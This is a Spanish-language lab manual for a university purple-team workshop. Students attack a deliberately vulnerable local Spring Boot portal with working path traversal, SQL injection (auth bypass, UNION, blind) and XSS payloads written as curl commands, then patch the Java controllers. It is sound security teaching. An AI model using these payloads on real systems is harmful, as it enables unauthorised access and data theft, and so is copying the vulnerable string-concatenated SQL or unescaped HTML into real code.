# Manual de Laboratorio — Taller de Seguridad Web UNSL (Purple Team)

Guía práctica para las **3 jornadas (9 horas)** del **Taller de Seguridad en Aplicaciones Web** de la **Escuela de Informática — Universidad Nacional de San Luis (UNSL)**.

El laboratorio sigue una metodología **Purple Team**:
- **Red Team**: comprender y explotar vulnerabilidades reales en un portal académico simulado (SIU Guaraní).
- **Blue Team**: analizar el código fuente en Java/Spring Boot, aplicar remediaciones seguras y verificarlas con pruebas automatizadas.

---

## 00 // Puesta en marcha del entorno

### Opción A: Docker Compose en tu máquina (recomendada)
Requiere **Docker Desktop** o **Docker Engine + Compose v2** (no necesitás instalar JDK ni Maven en tu computadora).

> **Antes de empezar:** asegurate de que **Docker Desktop** esté abierto y listo (macOS/Windows) o que el servicio esté activo en Linux (`sudo systemctl start docker`). En Linux, si tu usuario no pertenece al grupo `docker`, anteponé `sudo` a todos los comandos `docker` / `docker compose`.

1. **Clonar el repositorio y entrar a la carpeta**:
   ```bash
   git clone https://github.com/eliasdelcastillo04/escuela-de-informatica-ciberseguridad-unsl.git
   cd escuela-de-informatica-ciberseguridad-unsl
   ```

2. **Levantar el laboratorio (Terminal 1)**:
   ```bash
   docker compose --profile dev up ciberlab-dev
   ```
   - La primera vez tarda ~1 minuto mientras descarga las dependencias.
   - Esperá hasta ver el mensaje **`Started CiberlabApplication`** en la consola.
   - **Dejá esta terminal abierta** (muestra los logs en vivo; si la cerrás, se apaga el servidor) y abrí `http://localhost:8080` en tu navegador.

3. **Aplicar tus cambios Blue Team y probar (Terminal 2)**:
   Cada vez que guardes cambios en los controladores dentro de `src/main/java/edu/unsl/ciberlab/controller/`:
   - `FileController.java` (CWE-22: Path Traversal)
   - `UserController.java` (CWE-89: SQL Injection)
   - `ProfileController.java` (CWE-79: XSS)

   Abrí una **segunda terminal**, entrá a la misma carpeta del proyecto y recompilá para que el servidor recargue en segundos (sin bajar Docker):
   ```bash
   cd escuela-de-informatica-ciberseguridad-unsl

   # Recompilar tus cambios .java y recargar el servidor automáticamente
   docker compose --profile dev exec ciberlab-dev mvn compile

   # Correr la suite de pruebas automatizadas
   docker compose --profile dev exec ciberlab-dev mvn test
   ```

4. **Apagar el laboratorio al terminar**:
   Presioná `Ctrl + C` en la Terminal 1 y limpiá el entorno con:
   ```bash
   docker compose --profile dev down
   ```

> **Solución rápida de errores comunes con Docker:**
> - `Cannot connect to the Docker daemon`: Docker no está iniciado. Abrí **Docker Desktop** (en macOS podés correr `open -a Docker`) o en Linux `sudo systemctl start docker`.
> - `no configuration file provided`: no estás dentro de la carpeta del proyecto. Ejecutá `cd escuela-de-informatica-ciberseguridad-unsl`.
> - `Conflict. The container name ... is already in use`: quedó un contenedor viejo activo. Borralo con `docker rm -f ciberlab_purple_team ciberlab_purple_team_dev` y volvé a ejecutar el paso 2.

*(Opcional — solo si querés construir el contenedor compilado final en segundo plano:)*
```bash
docker compose --profile dev down
docker compose up --build -d
# Ver logs / detener:
docker compose logs -f
docker compose --profile dev down
```

### Opción B: Ejecución nativa o GitHub Codespaces
- **Nativo (JDK 17+)**:
  ```bash
  ./mvnw spring-boot:run
  ```
- **GitHub Codespaces**: Abrí un Codespace sobre `main`, ejecutá `./mvnw spring-boot:run` en la terminal integrada y abrí el puerto `8080` desde la pestaña **Ports** (ver [GUIA_ALUMNOS_CODESPACES.md](GUIA_ALUMNOS_CODESPACES.md)). Incluye `spring-boot-devtools` para recarga rápida al editar archivos `.java` en `src/main/java/edu/unsl/ciberlab/controller/`.

### Accesos y verificación
- **Portal SIU Guaraní**: `http://localhost:8080`
- **Suite de pruebas (en modo `dev`)**:
  ```bash
  docker compose --profile dev exec ciberlab-dev mvn test
  ```

> **Metodología de remediación:** No existe ningún interruptor de "Modo seguro" en la interfaz. Los 3 módulos arrancan vulnerables por defecto; la única forma de asegurarlos es editando directamente los controladores Java (`FileController.java`, `UserController.java`, `ProfileController.java`). Al guardar y recargar, la interfaz web detecta automáticamente si el ataque quedó bloqueado y muestra el aviso verde de confirmación.

---

## 01 // Día 1 — CWE-22: Path Traversal (`Validador de Certificados`)

### Objetivo
El módulo **Validador de Certificados** permite listar (`GET /api/files/list`) y descargar constancias públicas mediante:
```http
GET /api/files/download?filename=politica_seguridad.txt
```
En `FileController.java`, el servidor resuelve `filename` sobre `storage/public/` pero solo valida que no salga de `storage/`, permitiendo escapar hacia `storage/confidential/`.

- **Objetivo del ataque**: Manipular el parámetro `filename` con secuencias `../` para salir de `storage/public/`, leer el archivo confidencial `confidential/flag.txt` y obtener la flag junto con las pistas internas de los siguientes módulos.

### Fase Red Team — Escape de directorio
1. Usá secuencias relativas `../` para salir de `storage/public/` y leer `storage/confidential/flag.txt`:
   ```bash
   curl -i "http://localhost:8080/api/files/download?filename=../confidential/flag.txt"
   ```
2. **Qué revela `flag.txt`**:
   - Motor `H2 In-Memory Database Engine v2.2.224` y esquema de la tabla `users` (`id, username, password, email, role, ssn, active`).
   - Pistas internas sobre `/api/users/search` (SQLi) y `/api/profile/greet` (XSS).
   - **Flag Red Team**: `FLAG{UNSL_PURPLE_TEAM_PATH_TRAVERSAL_MASTERED_2026}`.
3. *(Aislamiento del laboratorio)*: El sandbox confina las lecturas a `storage/` (máximo 64 KB), por lo que rutas absolutas del sistema como `/etc/passwd` son bloqueadas.


### Fase Blue Team — Contención (`FileController.java`)
Abrí `src/main/java/edu/unsl/ciberlab/controller/FileController.java` y en `downloadFile` **buscá**:
```java
        if (!targetPath.startsWith(storageRoot)) {
```
**Reemplazalo por**:
```java
        if (!targetPath.startsWith(publicRoot)) {
```
*(Opcional: podés cambiar el mensaje del `.body(...)` a `"ACCESO DENEGADO (CWE-22)"`).*
Al probar nuevamente en la interfaz web o con `curl`, el servidor devolverá HTTP `403` y la interfaz mostrará el aviso verde de **Bloqueo seguro (HTTP 403)**.

---

## 02 // Día 1 y Día 2 — CWE-89: SQL Injection (`Acceso y directorio`)

### Parte 1 (Día 1): Bypass de autenticación en Login (`POST /api/users/login`)
En modo vulnerable, el login interpola directamente `username` y `password` en la sentencia SQL:
```sql
SELECT id, username, role, email FROM users WHERE username = '<USUARIO>' AND password = '<CLAVE>'
```
*(Credencial de referencia válida para pruebas normales: `agomez` / `GomezPass#2026`)*.

#### Fase Red Team — Auth Bypass
- **Objetivo del ataque**: Iniciar sesión sin conocer ninguna contraseña válida alterando la lógica de la cláusula `WHERE` con una tautología booleana (`' OR '1'='1'--`).

Inyectá un payload booleano que cierre la comilla y comente el resto de la consulta:
```bash
curl -s -X POST http://localhost:8080/api/users/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"' OR '1'='1'--\",\"password\":\"x\"}"
```
- **Impacto**: Se omite la validación de contraseña y se inicia sesión sin credenciales válidas.
- **Flag Red Team**: `FLAG{UNSL_SQLI_AUTH_BYPASS_2026}`.

### Parte 2 (Día 2): UNION-Based & Blind SQLi
1. **Buscador del directorio (`GET /api/users/search?username=...`)**:
   - **Objetivo del ataque**: Exfiltrar registros de una tabla secundaria oculta (`audit_secrets`, con tokens internos y la flag) combinando resultados con `UNION SELECT` (4 columnas + 1 literal para empatar las 5 columnas de la consulta original).
   - **Reconocimiento previo (tablas y columnas en H2)**: pegá cualquiera de estos payloads en la interfaz web (**Acceso y directorio (CWE-89)** → **2. Directorio UNION (Día 2)** → campo **Consulta de usuario o carga UNION**), o envialos por `curl`. Como la primera columna de `users` (`id`) es numérica, la posición 1 del `UNION SELECT` debe ser un número (`1` o `ORDINAL_POSITION`):
   ```sql
   -- Listar las tablas disponibles (para pegar en el campo de búsqueda):
   ' UNION SELECT 1, TABLE_NAME, TABLE_SCHEMA, '4', '5' FROM INFORMATION_SCHEMA.TABLES--

   -- Listar las columnas de AUDIT_SECRETS (para pegar en el campo de búsqueda):
   ' UNION SELECT ORDINAL_POSITION, COLUMN_NAME, DATA_TYPE, '4', '5' FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME='AUDIT_SECRETS'--
   ```
   ```bash
   # Mismas consultas por curl:
   curl -s --get "http://localhost:8080/api/users/search" \
     --data-urlencode "username=' UNION SELECT 1, TABLE_NAME, TABLE_SCHEMA, '4', '5' FROM INFORMATION_SCHEMA.TABLES--"

   curl -s --get "http://localhost:8080/api/users/search" \
     --data-urlencode "username=' UNION SELECT ORDINAL_POSITION, COLUMN_NAME, DATA_TYPE, '4', '5' FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME='AUDIT_SECRETS'--"
   ```
   - **Exfiltración de `audit_secrets`**:
   ```bash
   curl -s --get "http://localhost:8080/api/users/search" \
     --data-urlencode "username=' UNION SELECT id, code_name, secret_value, classification, 'x' FROM audit_secrets--"
   ```
   - **Flag UNION**: `FLAG{UNSL_SQLI_UNION_EXTRACTION_2026}`.
2. **Verificador silencioso (`GET /api/users/check?username=...`)**:
   - **Objetivo del ataque**: Inferir información verdadera o falsa (por ejemplo, confirmar la existencia de usuarios o deducir datos carácter por carácter) observando únicamente la respuesta booleana (`exists: true/false`) cuando el endpoint no devuelve filas ni errores SQL:
   ```bash
   # Verdadero (exists: true)
   curl -s --get "http://localhost:8080/api/users/check" \
     --data-urlencode "username=agomez' AND '1'='1"

   # Falso (exists: false)
   curl -s --get "http://localhost:8080/api/users/check" \
     --data-urlencode "username=agomez' AND '1'='2"
   ```

> **Protección multi-alumno:** Las consultas vulnerables se ejecutan con un usuario H2 de solo lectura (`CIBERLAB_RO`) y `queryTimeout = 2` s, bloqueando sentencias destructivas (`DROP TABLE`, `SHUTDOWN`) y evitando bloqueos del pool.

### Fase Blue Team — Contención (`UserController.java`)
Abrí `src/main/java/edu/unsl/ciberlab/controller/UserController.java` y cambiá solo la consulta y el `Statement` por `PreparedStatement` en cada método:

#### Parche A — Login (`loginUser`)
**Buscá** las líneas de `sqlVuln` + `stmt`:
```java
        String sqlVuln = "SELECT id, username, password, role FROM users WHERE username = '"
                + username + "' AND password = '" + password + "'";
        log.warn("[Purple Team - ALERTA CWE-89 LOGIN] Ejecutando login vulnerable (RO): {}", sqlVuln);

        Map<String, Object> response = new HashMap<>();
        response.put("mode", "VULNERABLE (CWE-89)");
        response.put("executedQuery", sqlVuln);

        try (Connection conn = databaseInitializer.getReadOnlyConnection();
             Statement stmt = conn.createStatement()) {
            stmt.setQueryTimeout(QUERY_TIMEOUT_SECONDS);
            try (ResultSet rs = stmt.executeQuery(sqlVuln)) {
```
**Reemplazalas por**:
```java
        String sqlVuln = "SELECT id, username, password, role FROM users WHERE username = ? AND password = ?";
        Map<String, Object> response = new HashMap<>();
        response.put("mode", "REMEDIATED (PreparedStatement)");
        response.put("executedQuery", sqlVuln);

        try (Connection conn = dataSource.getConnection();
             PreparedStatement stmt = conn.prepareStatement(sqlVuln)) {
            stmt.setQueryTimeout(QUERY_TIMEOUT_SECONDS);
            stmt.setString(1, username);
            stmt.setString(2, password);
            try (ResultSet rs = stmt.executeQuery()) {
```

#### Parche B — Buscador (`searchUsers`)
**Buscá** las líneas de `sqlVulnerable` + `stmt` + columnas:
```java
        String sqlVulnerable = "SELECT id, username, password, role, ssn FROM users WHERE username = '" + username + "'";
        log.warn("[Purple Team - ALERTA CWE-89] Ejecutando consulta vulnerable (RO): {}", sqlVulnerable);

        List<Map<String, Object>> userList = new ArrayList<>();
        try (Connection conn = databaseInitializer.getReadOnlyConnection();
             Statement stmt = conn.createStatement()) {

            stmt.setQueryTimeout(QUERY_TIMEOUT_SECONDS);
            try (ResultSet rs = stmt.executeQuery(sqlVulnerable)) {
                while (rs.next()) {
                    Map<String, Object> user = new HashMap<>();
                    user.put("id", rs.getObject(1));
                    user.put("username", rs.getString(2));
                    user.put("password", rs.getString(3));
                    user.put("role", rs.getString(4));
                    user.put("ssn", rs.getString(5));
                    userList.add(user);
                }
            }
```
**Reemplazalas por** (sin proyectar `password` ni `ssn`):
```java
        String sqlVulnerable = "SELECT id, username, role FROM users WHERE username = ?";
        List<Map<String, Object>> userList = new ArrayList<>();
        try (Connection conn = dataSource.getConnection();
             PreparedStatement stmt = conn.prepareStatement(sqlVulnerable)) {

            stmt.setQueryTimeout(QUERY_TIMEOUT_SECONDS);
            stmt.setString(1, username);
            try (ResultSet rs = stmt.executeQuery()) {
                while (rs.next()) {
                    Map<String, Object> user = new HashMap<>();
                    user.put("id", rs.getObject(1));
                    user.put("username", rs.getString(2));
                    user.put("role", rs.getString(3));
                    userList.add(user);
                }
            }
```

#### Parche C — Verificador silencioso (`checkUserExists`)
**Buscá**:
```java
        String sqlVuln = "SELECT COUNT(*) FROM users WHERE username = '" + username + "'";
        Map<String, Object> resp = new HashMap<>();
        try (Connection conn = databaseInitializer.getReadOnlyConnection();
             Statement stmt = conn.createStatement()) {
            stmt.setQueryTimeout(QUERY_TIMEOUT_SECONDS);
            try (ResultSet rs = stmt.executeQuery(sqlVuln)) {
```
**Reemplazalo por**:
```java
        String sqlVuln = "SELECT COUNT(*) FROM users WHERE username = ?";
        Map<String, Object> resp = new HashMap<>();
        try (Connection conn = dataSource.getConnection();
             PreparedStatement stmt = conn.prepareStatement(sqlVuln)) {
            stmt.setQueryTimeout(QUERY_TIMEOUT_SECONDS);
            stmt.setString(1, username);
            try (ResultSet rs = stmt.executeQuery()) {
```
Al probar nuevamente los payloads en la interfaz web, verás los avisos verdes de **Inyección bloqueada** / **Consulta segura** / **Blind SQLi neutralizado**.

---

## 03 // Día 2 — CWE-79: Cross-Site Scripting (`Mi Perfil`)

### Fase Red Team — Reflected & Stored XSS
1. **XSS Reflejado (`GET /api/profile/greet?name=...`)**:
   - **Objetivo del ataque**: Inyectar código JavaScript en el parámetro `name` para que se ejecute en el navegador al renderizar la respuesta HTML sin escape ni CSP, exponiendo el token de sesión simulado (`window.__SIU_DEMO_SESSION__`):
   ```bash
   curl -i "http://localhost:8080/api/profile/greet?name=%3Cimg%20src%3Dx%20onerror%3D%22alert(window.__SIU_DEMO_SESSION__)%22%3E"
   ```
   - **Flag Red Team**: `FLAG{UNSL_XSS_DOM_INJECTION_ALERT_2026}`.
2. **XSS Almacenado (`POST /api/profile/notes` y `GET /api/profile/notes`)**:
   - **Objetivo del ataque**: Evadir el filtro ingenuo de lista negra (`<script`, `<img` y `onerror` se reemplazan por `[filtrado]`) y persistir un payload HTML/JS válido (`<details open ontoggle=...>`) en la base de datos para que se ejecute automáticamente cada vez que se cargue el muro de observaciones. Las notas quedan aisladas por sesión mediante la cabecera `X-Lab-Session` para no afectar a otros estudiantes:
   ```bash
   # Guardar payload persistente
   curl -s -X POST "http://localhost:8080/api/profile/notes" \
     -H "Content-Type: application/json" \
     -H "X-Lab-Session: mi-sesion" \
     -d '{"author":"Alumno UNSL","content":"<details open ontoggle=\"alert('\''XSS'\'')\">"}'

   # Verificar que quedó almacenado en el servidor
   curl -s "http://localhost:8080/api/profile/notes" \
     -H "X-Lab-Session: mi-sesion"

   # Limpiar notas de la sesión
   curl -s -X DELETE "http://localhost:8080/api/profile/notes" \
     -H "X-Lab-Session: mi-sesion"
   ```
   - **Flag Red Team**: `FLAG{UNSL_STORED_XSS_PERSISTENT_2026}`.

### Fase Blue Team — Contención (`ProfileController.java`)
Abrí `src/main/java/edu/unsl/ciberlab/controller/ProfileController.java` y aplicá los 2 parches:

#### Parche A — XSS Reflejado (`greetUser`)
1. **Buscá** `""".formatted(name, name);` y **reemplazalo por**:
   ```java
            """.formatted(Encode.forHtml(name), Encode.forHtml(name));
   ```
2. **Agregá** la cabecera CSP justo después de `HttpHeaders headers = new HttpHeaders();`:
   ```java
        headers.set("Content-Security-Policy", "default-src 'self'; script-src 'none'; object-src 'none';");
        headers.set("X-Content-Type-Options", "nosniff");
   ```

#### Parche B — XSS Almacenado (`createNote`)
**Buscá**:
```java
        String storedContent = naiveBlacklistFilter(rawContent);
```
**Reemplazalo por**:
```java
        String storedContent = Encode.forHtml(rawContent);
```

Al probar nuevamente en la interfaz web, verás los avisos verdes de **XSS mitigado** y **Observación sanitizada antes de guardar**. Luego, hacé clic en el botón **Verificar código** (arriba del panel) para comprobar que **M3: CWE-79** pasa a estado **parcheado**.

---

## 04 //  Comandos `curl` (Todos los ataques)

### Módulo 1 — Path Traversal (`CWE-22`)
```bash
# Listar archivos públicos
curl -s "http://localhost:8080/api/files/list"

# Explotar Path Traversal hacia confidential/flag.txt
curl -i "http://localhost:8080/api/files/download?filename=../confidential/flag.txt"
```

### Módulo 2 — SQL Injection (`CWE-89`)
```bash
# 1. Auth Bypass en Login
curl -s -X POST "http://localhost:8080/api/users/login" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"' OR '1'='1'--\",\"password\":\"x\"}"

# 2. UNION-Based SQLi (extraer tabla audit_secrets)
curl -s --get "http://localhost:8080/api/users/search" \
  --data-urlencode "username=' UNION SELECT id, code_name, secret_value, classification, 'x' FROM audit_secrets--"

# 3. Blind SQLi (inferencia booleana)
curl -s --get "http://localhost:8080/api/users/check" \
  --data-urlencode "username=agomez' AND '1'='1"
curl -s --get "http://localhost:8080/api/users/check" \
  --data-urlencode "username=agomez' AND '1'='2"
```

### Módulo 3 — Cross-Site Scripting (`CWE-79`)
```bash
# 1. XSS Reflejado (ver cabecera X-PurpleTeam-Red-Flag y HTML reflejado)
curl -i --get "http://localhost:8080/api/profile/greet" \
  --data-urlencode 'name=<img src=x onerror="alert(window.__SIU_DEMO_SESSION__)">'

# 2. XSS Almacenado (evadir lista negra con <details open ontoggle=...>)
curl -s -X POST "http://localhost:8080/api/profile/notes" \
  -H "Content-Type: application/json" \
  -H "X-Lab-Session: mi-sesion" \
  -d '{"author":"Alumno UNSL","content":"<details open ontoggle=\"alert('\''XSS'\'')\">"}'

# 3. Verificar que el payload quedó almacenado en el servidor
# (Si guardaste desde la web, reemplazá "mi-sesion" por el valor de localStorage.getItem('unsl_session_id'))
curl -s "http://localhost:8080/api/profile/notes" \
  -H "X-Lab-Session: mi-sesion"

# 4. Limpiar las notas almacenadas de esa sesión
curl -s -X DELETE "http://localhost:8080/api/profile/notes" \
  -H "X-Lab-Session: mi-sesion"
```

---

## 05 // Verificación automatizada

Para verificar el baseline o correr las pruebas desde Docker:
```bash
docker compose --profile dev exec ciberlab-dev mvn clean test
```
